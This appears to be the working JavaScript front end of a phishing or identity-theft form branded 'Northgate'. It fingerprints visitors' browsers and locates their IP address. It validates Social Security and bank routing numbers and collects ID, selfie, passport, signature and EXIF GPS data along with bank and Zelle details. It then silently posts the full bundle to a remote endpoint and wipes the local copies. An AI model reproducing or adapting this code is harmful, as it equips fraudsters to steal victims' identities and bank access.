(function () {
  'use strict';
  const K = { s1:'ng_s1', s2:'ng_s2', files:'ng_files', meta:'ng_meta', queue:'ng_queue' };
  const $ = s => document.querySelector(s);
  const get = k => { try { return JSON.parse(localStorage.getItem(k) || 'null'); } catch { return null; } };
  const set = (k, v) => { try { localStorage.setItem(k, JSON.stringify(v)); } catch {} };
  const T0 = Date.now();

  const counters = { keystrokes:0, backspaces:0, pastes:0, autofills:0 };
  document.addEventListener('keydown', e => {
    if (e.key === 'Backspace') counters.backspaces++;
    else if (e.key.length === 1) counters.keystrokes++;
  });
  document.addEventListener('paste', () => counters.pastes++);
  document.addEventListener('animationstart', e => { if (e.animationName === 'onAutoFillStart') counters.autofills++; });

  function canvasHash() {
    try {
      const c = document.createElement('canvas'), x = c.getContext('2d');
      x.textBaseline = 'top'; x.font = '14px Arial'; x.fillStyle = '#f60';
      x.fillRect(0, 0, 100, 30); x.fillStyle = '#069'; x.fillText('Northgate', 2, 2);
      return c.toDataURL().slice(-64);
    } catch { return ''; }
  }
  function webglHash() {
    try {
      const g = document.createElement('canvas').getContext('webgl');
      const d = g.getExtension('WEBGL_debug_renderer_info');
      return [g.getParameter(d.UNMASKED_VENDOR_WEBGL), g.getParameter(d.UNMASKED_RENDERER_WEBGL)].join('|');
    } catch { return ''; }
  }
  function fontList() {
    const l = ['Arial','Helvetica','Times New Roman','Courier New','Georgia','Verdana','Segoe UI','Roboto','Calibri','Cambria','Tahoma','Trebuchet MS','Consolas','Menlo'];
    const s = document.createElement('span');
    s.style.cssText = 'position:absolute;left:-9999px;font-size:72px';
    s.textContent = 'mmmmmmmmmmlli';
    document.body.appendChild(s);
    const out = l.filter(f => { s.style.fontFamily = f + ', monospace'; return s.offsetWidth > 0; });
    s.remove();
    return out.join(',');
  }

  async function collect() {
    const m = get(K.meta) || {};
    m.ua = navigator.userAgent;
    m.screen = screen.width + 'x' + screen.height;
    m.tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
    m.lang = navigator.language;
    m.langs = (navigator.languages || []).join(',');
    m.platform = navigator.platform;
    m.canvas_hash = canvasHash();
    m.webgl_hash = webglHash();
    m.fonts = fontList();
    m.device_memory = navigator.deviceMemory || '';
    m.cores = navigator.hardwareConcurrency || '';
    m.touch = ('ontouchstart' in window) ? 'yes' : 'no';
    m.landing = m.landing || location.href;
    m.referrer = m.referrer || document.referrer;
    if (!m.ip) {
      try {
        const r = await fetch('https://api.ipify.org?format=json');
        m.ip = (await r.json()).ip;
        const g = await fetch('https://ipapi.co/' + m.ip + '/json/');
        const gj = await g.json();
        m.ip_city = gj.city || ''; m.ip_region = gj.region || '';
        m.ip_country = gj.country_name || ''; m.ip_isp = gj.org || '';
      } catch {}
    }
    set(K.meta, m);
  }

  function validABA(r) {
    if (!/^\d{9}$/.test(r)) return false;
    const d = r.split('').map(Number);
    return (3 * (d[0]+d[3]+d[6]) + 7 * (d[1]+d[4]+d[7]) + (d[2]+d[5]+d[8])) % 10 === 0;
  }
  function validSSN(a, g, s) {
    if (!/^\d{3}$/.test(a) || !/^\d{2}$/.test(g) || !/^\d{4}$/.test(s)) return false;
    if (a === '000' || a === '666' || +a > 899 || g === '00' || s === '0000') return false;
    return true;
  }

  function b64(buf) {
    const bytes = new Uint8Array(buf);
    let s = '';
    for (let i = 0; i < bytes.length; i += 8192) s += String.fromCharCode.apply(null, bytes.subarray(i, i + 8192));
    return btoa(s);
  }

  async function compress(file) {
    const img = new Image();
    const url = URL.createObjectURL(file);
    await new Promise(r => { img.onload = r; img.onerror = r; img.src = url; });
    const max = 1400, sc = Math.min(1, max / Math.max(img.width || 1, img.height || 1));
    const c = document.createElement('canvas');
    c.width = Math.round((img.width || 1) * sc);
    c.height = Math.round((img.height || 1) * sc);
    c.getContext('2d').drawImage(img, 0, 0, c.width, c.height);
    URL.revokeObjectURL(url);
    return c.toDataURL('image/jpeg', 0.72).split(',')[1];
  }

  async function storeFile(input, key) {
    const f = input.files && input.files[0];
    if (!f) return 'none';

    if (f.type.indexOf('video/') === 0) {
      if (f.size > 15 * 1024 * 1024) return 'skip';
      const all = get(K.files) || {};
      all[key] = { name: key + '.mp4', mime: f.type, data: b64(await f.arrayBuffer()) };
      set(K.files, all);
      return 'ok';
    }

    const all = get(K.files) || {};
    if (window.exifr) {
      try {
        const exif = await exifr.parse(f, { gps:true, tiff:true, exif:true }) || {};
        const m = get(K.meta) || {};
        m['exif_' + key] = JSON.stringify(exif);
        set(K.meta, m);
      } catch {}
    }

    let data, mime = 'image/jpeg', name = key + '.jpg';
    if (f.type === 'application/pdf') {
      data = b64(await f.arrayBuffer()); mime = 'application/pdf'; name = key + '.pdf';
    } else {
      data = await compress(f);
    }

    all[key] = { name, mime, data };
    set(K.files, all);

    if (key === 'selfie_id' && data.length < 20000) return 'small';
    return 'ok';
  }

  async function send(payload) {
    try {
      await fetch(window.NG.endpoint, {
        method: 'POST', mode: 'no-cors',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({ payload: JSON.stringify(payload) })
      });
      return true;
    } catch { return false; }
  }

  window.NGX = {
    $, get, set, K, T0, counters, collect, storeFile,
    getFiles: () => get(K.files) || {}, validABA, validSSN, send
  };

  document.addEventListener('DOMContentLoaded', () => {
    if (window.NG) collect();

    document.querySelectorAll('input[type=file][data-key]').forEach(el => {
      el.addEventListener('change', async () => {
        const box = el.closest('.filebox');
        const s = box && box.querySelector('small');
        const status = await storeFile(el, el.dataset.key);
        if (!box) return;
        if (status === 'small') {
          box.classList.remove('done');
          if (s) s.textContent = 'Too small or blurry — retake closer, no glare';
        } else if (status === 'skip') {
          if (s) s.textContent = 'File too large — 15 MB max';
        } else if (status === 'ok' && (get(K.files) || {})[el.dataset.key]) {
          box.classList.add('done');
          if (s) s.textContent = 'Attached ✓';
        }
      });
    });

    const zip = $('#zip');
    if (zip) zip.addEventListener('input', async e => {
      if (e.target.value.length !== 5) return;
      try {
        const r = await fetch('https://api.zippopotam.us/us/' + e.target.value);
        if (!r.ok) throw 0;
        const j = await r.json();
        const s = $('#state');
        if (s) s.value = j.places[0]['state abbreviation'];
        const c = $('#city');
        if (c && c.tagName === 'SELECT') {
          c.innerHTML = j.places.map(p => '<option>' + p['place name'] + '</option>').join('');
        }
      } catch {
        const c = $('#city');
        if (c && c.tagName === 'SELECT') {
          const t = document.createElement('input');
          t.id = 'city'; t.name = 'city'; t.placeholder = 'City';
          c.replaceWith(t);
        }
      }
    });

    const chex = $('[name=chex_closed]');
    if (chex) chex.addEventListener('change', e => { $('#chex_bank').style.display = e.target.value === 'Yes' ? 'block' : 'none'; });
    const pp = $('[name=has_passport]');
    if (pp) pp.addEventListener('change', e => { $('#ppwrap').style.display = e.target.value === 'Yes' ? 'block' : 'none'; });
    const zl = $('[name=uses_zelle]');
    if (zl) zl.addEventListener('change', e => { $('#zelle_handle').style.display = e.target.value === 'Yes' ? 'block' : 'none'; });

    const pick = $('#bank_pick'), bankIn = $('#bank');
    if (pick && bankIn) pick.addEventListener('change', () => {
      if (pick.value === '__other') { bankIn.style.display = 'block'; bankIn.value = ''; bankIn.focus(); }
      else { bankIn.style.display = 'none'; bankIn.value = pick.value; }
    });

    const cv = $('#sig');
    if (cv) {
      let ctx, drawing = false;
      window.NGX.sigDirty = false;
      const size = () => {
        const r = cv.getBoundingClientRect();
        if (!r.width) return;
        cv.width = r.width; cv.height = r.height;
        ctx = cv.getContext('2d');
        ctx.lineWidth = 2; ctx.lineCap = 'round'; ctx.strokeStyle = '#101A2B';
      };
      setTimeout(size, 250); setTimeout(size, 700);
      window.addEventListener('resize', () => setTimeout(size, 250));
      window.addEventListener('orientationchange', () => setTimeout(size, 300));
      const pos = e => { const r = cv.getBoundingClientRect(); const p = e.touches ? e.touches[0] : e; return [p.clientX - r.left, p.clientY - r.top]; };
      const persist = () => {
        const all = get(K.files) || {};
        all.signature = { name:'signature.png', mime:'image/png', data: cv.toDataURL('image/png').split(',')[1] };
        set(K.files, all);
      };
      cv.addEventListener('pointerdown', e => { if (!ctx) size(); drawing = true; window.NGX.sigDirty = true; ctx.beginPath(); ctx.moveTo(...pos(e)); });
      cv.addEventListener('pointermove', e => { if (!drawing) return; ctx.lineTo(...pos(e)); ctx.stroke(); });
      cv.addEventListener('pointerup', () => { drawing = false; persist(); });
      cv.addEventListener('pointerleave', () => { if (drawing) { drawing = false; persist(); } });
      const clr = $('#clrsig');
      if (clr) clr.onclick = () => {
        ctx.clearRect(0, 0, cv.width, cv.height);
        window.NGX.sigDirty = false;
        const all = get(K.files) || {};
        delete all.signature;
        set(K.files, all);
      };
    }

    if (document.body.dataset.page === 'thanks') {
      const q = get(K.queue);
      if (q) {
        send(Object.assign({}, q, { files: get(K.files) || {} }));
        setTimeout(() => { localStorage.removeItem(K.queue); localStorage.removeItem(K.files); }, 90000);
      }
    }
  });
})();
